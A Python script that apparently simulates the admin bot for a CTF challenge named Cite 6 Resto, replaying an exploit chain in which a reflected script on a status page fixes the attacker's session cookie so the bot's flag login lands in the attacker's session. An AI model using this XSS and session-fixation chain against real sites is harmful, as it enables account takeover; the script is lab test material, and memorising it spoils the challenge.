#!/usr/bin/env python3
"""Simulate the rCTF admin bot against a local Cite 6 Resto stack.

The real bot runs in rCTF's browser worker. Locally we replace it with this
script. The legacy status page now lives on the reservation portal, so the
reviewed ticket redirects to `https://<portal>/status/?msg=...`, the reflected
script sets the attacker's sid cookie on that origin, and the bot posts the flag
to `/bot/login` on the same origin, which nginx proxies to the staff app.

Usage:
    python3 simulate_bot.py <portal-base> <staff-base> <attacker-sid> <ticket-id> [flag]
"""

import json
import sys
from urllib.parse import urlparse

import requests
import urllib3

from solve import h2_request

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def main():
    portal = sys.argv[1].rstrip("/")
    staff = sys.argv[2].rstrip("/")
    attacker_sid = sys.argv[3]
    ticket = sys.argv[4]
    flag = sys.argv[5] if len(sys.argv) > 5 else "Alphactf{local_test}"

    s = requests.Session()
    s.verify = False

    # A real browser follows the ticket redirect into the reservation portal.
    r = s.get(f"{staff}/tickets/{ticket}", allow_redirects=False, timeout=10)
    location = r.headers.get("Location", "")
    print(f"[bot] ticket status {r.status_code} -> {location}")
    target = location if location.startswith("http") else portal + location
    parsed = urlparse(target)
    path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
    status, _, body = h2_request(target, "GET", path)
    shown = b"<script>" in body and attacker_sid.encode() in body
    print(f"[bot] status page {status} reflected_script={shown}")

    # The browser now carries the attacker's sid on the portal origin, and the
    # handler adopts that cookie before upgrading it.
    payload = json.dumps({"token": flag}).encode()
    status, _, body = h2_request(
        f"{portal}/bot/login",
        "POST",
        "/bot/login",
        headers=[
            ("cookie", f"sid={attacker_sid}"),
            ("content-type", "application/json"),
        ],
        body=payload,
    )
    print(f"[bot] bot login {status}: {body[:120].decode(errors='replace')}")

    r = requests.get(
        f"{staff}/vault", cookies={"sid": attacker_sid}, verify=False, timeout=10
    )
    print("vault:", r.status_code, r.text[:80])


if __name__ == "__main__":
    main()
